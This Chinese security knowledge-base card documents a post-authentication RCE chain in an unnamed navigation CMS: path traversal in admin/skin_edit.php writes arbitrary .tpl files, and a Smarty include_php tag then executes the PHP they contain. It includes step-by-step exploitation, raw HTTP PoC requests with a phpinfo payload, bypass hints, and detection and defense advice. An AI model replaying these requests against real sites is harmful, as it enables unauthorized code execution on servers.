---
id: web-php-file-inclusion-theme-tpl-write-include-php-tag-rce
title: 某导航系统后台 skin_edit.php 路径穿越写任意 .tpl + 模板引擎 include_php 标签被编译为 include：写入 tpl 的 PHP 代码绕过编译期 <?php 过滤直接执行 getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: admin-tpl-write-include-php-tag-file-inclusion-rce
tags:
- php
- file-inclusion
- template
- arbitrary-file-write
- path-traversal
- include-php
- rce
- admin
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1463
  verified_at: '2026-12-21T08:11:56+08:00'
  notes: 已对照原文全文与4张配图核对：admin/skin_edit.php type=ok 分支 $path=ROOT.templates.name.aa.tpl 的 file_put_contents 任意 .tpl 写入、模板编译流程（获取路径→Display→Fetch→读取→编译→过滤<?→处理tags→输出）、Smarty_Compiler.class.php 的 case include_php → _compile_include_php_tag 编译为 include、先写 test.tpl 再覆盖 index.tpl 为 include_php 标签并访问 /admin/index.php 的步骤与4张截图一致；匿名化到位（无产品名及其变体、无作者/站点/靶场名，标签前缀以 <prefix> 占位，后台凭据未入卡）；affected_versions 留空正确（原文未给版本区间），无 CVE；dedup 与库内 Smarty {php} 标签卡等5张 related 均非同链（本条为 include_php 标签 include 外部文件 + skin_edit.php 路径穿越任意 tpl 写入），dedup_review 成立。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-theme-tpl-write-include-php-tag-rce/
draft: false
kb_aliases:
- 模板标签 include_php getshell
- 后台模板编辑路径穿越任意 tpl 写入
- skin_edit.php 任意模板文件写入
- include_php file= 模板文件包含
- Smarty include_php 标签利用
- tpl 写入 加 include_php 包含 RCE
- 编译期过滤 php 标签 绕过
---

# 一句话结论

某导航系统（自研模板框架，标签形如 `<!--<prefix>[tag ...]-->`）的后台模板保存接口 `admin/skin_edit.php` 在 `type=ok` 分支执行 `$path = ROOT.'/templates/'.$name.'/'.$_GET['aa'].'.tpl'; file_put_contents($path, $_POST['content']);`，`name`/`aa` 均未过滤 `../` → 可向任意路径写 `.tpl` 文件（如 `name=../admin/&aa=test` 写入 `/admin/test.tpl`）。虽然该框架在模板编译期会过滤 `<?php`/`?>` 等敏感字符，但模板编译器保留了 `include_php` 标签（编译成 include 调用）：再把 `/admin/templates/index.tpl` 覆盖为 `<!--<prefix>[include_php file="test.tpl"]-->`，访问 `/admin/index.php` 时即 include 先前写入的 `test.tpl`，其中的 `<?php phpinfo();?>` 直接执行 → RCE。

# 原理

- **模板保存任意写**：`admin/skin_edit.php`（后台鉴权后）在 `type == "ok"` 时 `$path = ROOT.'/templates/'.$name.'/'.$_GET['aa'].'.tpl'`，随后 `file_put_contents($path, $_POST['content'])`；`type`/`name`/`aa` 三者可控，`../` 可穿出 templates 目录；扩展名固定 `.tpl`，但能覆盖任意已有模板或新建任意 `.tpl` 文件。原文用 `name ../admin/` 与 `name=../admin/templates/` 分别落到 `/admin/test.tpl` 与 `/admin/templates/index.tpl`。
- **模板引擎工作流**（原文图 1）：获取模板路径 → display 函数 → fetch 函数 → 读取模板信息 → 编译模板信息 → 过滤恶意代码（如 `<?`）→ 处理 tags → 输出并存储。直接往 tpl 里写 `<?php ...?>` 在编译期被过滤，故常规写法不执行。
- **include_php 标签保留**：编译器 `include/smarty/Smarty_Compiler.class.php` 的 `_compile_tag()` 在 `switch ($tag_command)` 中有 `case 'include_php': return $this->_compile_include_php_tag($tag_args);` —— 模板里的 `include_php` 标签被编译为对指定文件的 include（等价文件包含），被包含文件按原生 PHP 执行，不经过模板编译器的 `<?php` 过滤。
- **两步组合**：先用任意写把 `<?php phpinfo();?>` 放进 `/admin/test.tpl`（`templates/../admin/test.tpl`），再覆盖 `/admin/templates/index.tpl` 为 `include_php file="test.tpl"` 标签，访问 `/admin/index.php` 渲染模板时 include 相对 admin 目录的 `test.tpl` → PHP 执行（原文截图：phpinfo，PHP 5.4.45 / Windows Server 2008 R2 SP1）。

# 触发条件

- 已取得后台管理员会话（原文直接用该产品公开的 SQL 注入/任意文件下载漏洞拿到后台账号登录）。
- `admin/skin_edit.php` 可访问且后台鉴权通过。
- `/admin/templates/index.tpl` 会被渲染（访问 `/admin/index.php` 触发）。

# 利用步骤

1. 登录后台。
2. POST `admin/skin_edit.php?type=ok&name=../admin/&aa=test`，`content=<?php phpinfo();?>` → 写入 `/admin/test.tpl`（回显「修改模板成功！」）。
3. POST `admin/skin_edit.php?type=ok&name=../admin/templates/&aa=index`，`content=<!--<prefix>[include_php file="test.tpl"]-->` → 覆盖 `/admin/templates/index.tpl`。
4. 访问 `/admin/index.php` → 渲染模板触发 include_php → include `test.tpl` → PHP 代码执行。

# PoC

```http
POST /admin/skin_edit.php?type=ok&name=../admin/&aa=test HTTP/1.1
Content-Type: application/x-www-form-urlencoded

content=<?php phpinfo();?>
```

```http
POST /admin/skin_edit.php?type=ok&name=../admin/templates/&aa=index HTTP/1.1
Content-Type: application/x-www-form-urlencoded

content=<!--<prefix>[include_php file="test.tpl"]-->
```

随后 `GET /admin/index.php`，页面输出 phpinfo（原文图 4）。

# 变体与关联

- 模板写马同族：[[web-php-rce-hongcms-template-save-file-traversal-overwrite]]（模板保存穿越覆写 PHP 文件）、[[web-generic-file-upload-ucms-admin-fileedit-arbitrary-write-php]]（后台文件编辑任意写）、[[web-generic-ssti-ljcms-admin-template-smarty-file-put-contents]] 与 [[web-generic-ssti-otcms-admin-template-smarty-rce]]（Smarty 模板标签求值 RCE）。
- `include_php` 是 Smarty 2 遗留标签（Smarty 3 已移除）；模板引擎禁用 `<?php` 编译标签但保留 include_php 时，可用它把被包含文件的 PHP 代码带进来执行。
- 原文提到的旁路（未实测，仅引用他人文章）：Windows 文件名规则 `aa=1.php:`（尾冒号）试图绕过固定 `.tpl` 后缀，以及 IIS 下用 `<<<` 写入的技巧。

# 检测与防御

- 检测：`skin_edit.php` 请求的 `name`/`aa` 含 `../`；templates 目录外（如 admin 目录）出现新 `.tpl`；模板文件中出现 `include_php` 标签；访问 `/admin/index.php` 后出现 phpinfo/webshell 特征。
- 防御：模板保存对模板名做白名单/basename 校验、拒绝 `../`；移除模板引擎 `include_php` 等可执行标签；模板目录与 admin 目录写权限收紧；后台强口令且不暴露公网。
